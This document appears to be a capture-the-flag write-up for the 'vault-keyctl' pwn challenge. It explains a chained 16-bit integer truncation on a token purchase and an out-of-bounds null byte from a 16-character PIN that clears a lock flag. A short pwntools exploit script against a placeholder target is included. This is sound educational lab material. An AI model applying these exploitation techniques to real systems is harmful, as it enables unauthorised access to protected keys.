# Vault KeyCtl : Pwn · Integer truncation + OOB null byte

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-731AD22253253D2B`
> Repository: DazBot13-boopt/hackerlab-benin-2026-wu
> Original path: pwn/vault-keyctl.md
> Source: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/pwn/vault-keyctl.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Hackerlab Benin 2026 Wu
**Difficulty:** 

## Description

Le CLI HSM vault-keyctl a deux vulnérabilités chaînées : un overflow entier sur l'achat de tokens (coût vérifié sur 16 bits seulement) et un null byte OOB lors de la saisie du PIN (NUL terminal écrit hors du buffer PIN, écrase un flag de verrouillage sur la stack). Les deux combinés donnent accès à l'export de la master key.

## Concept

Le CLI HSM vault-keyctl a deux vulnérabilités chaînées : un overflow entier sur l'achat de tokens (coût vérifié sur 16 bits seulement) et un null byte OOB lors de la saisie du PIN (NUL terminal écrit hors du buffer PIN, écrase un flag de verrouillage sur la stack). Les deux combinés donnent accès à l'export de la master key.

## Objective

Reproduce the documented solution for Vault KeyCtl : Pwn · Integer truncation + OOB null byte and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnérabilité 1 : integer truncation sur Token Market
- Vulnérabilité 2 : null byte OOB sur le PIN
- Exploitation complète
- Exploitation complète (command 2)

## Tools

python, pwntools

## Phases

### analysis: Vulnérabilité 1 : integer truncation sur Token Market

La commande buy calcule le coût qty * 50 en 32 bits, mais la comparaison avec le solde (cmp dx, credits) n'utilise que les 16 bits de poids faible (dx). Un dépassement fait repasser le coût apparent à zéro. Avec qty=1311 : 1311 * 50 = 65550. En 16 bits : 65550 & 0xffff = 14. Le solde initial est 1000 crédits, donc 14 ≤ 1000 passe. On obtient 1311 tokens, ce qui dépasse le seuil de 500 tokens requis pour le niveau ELEVATED.

Documented artifact:
buy qty=1311

### analysis: Vulnérabilité 2 : null byte OOB sur le PIN

La commande export demande un PIN. movb 0, pin[len] place le terminateur NUL à pin[maxlen] (position 16 sur un buffer de 16 bytes). Ce NUL écrase un octet de lock_flag adjacent sur la stack à rsp+0x30. La vérification FNV-1a du PIN est calculée mais jamais comparée au résultat attendu. Il suffit de fournir un PIN de 16 caractères quelconques pour déclencher l'écriture du NUL et déverrouiller l'export.

```bash
export PIN=AAAAAAAAAAAAAAAA
```

### exploitation: Exploitation complète

La master key est affichée via getenv("FLAG") après déverrouillage :

```python
from pwn import *

io = remote("{target_ip}", 9000)
io.sendlineafter(b"> ", b"buy qty=1311")
io.sendlineafter(b"> ", b"export")
io.sendlineafter(b"PIN: ", b"A" * 16)
io.recvuntil(b"FLAG")
print(io.recvline())
```

### exploitation: Exploitation complète (command 2)

La master key est affichée via getenv("FLAG") après déverrouillage :

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/hackerlab-benin-2026-wu`
- Path: `pwn/vault-keyctl.md`
- Commit: `facce28709e521f4750037cadaaef9d6356eb723`
- URL: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/pwn/vault-keyctl.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
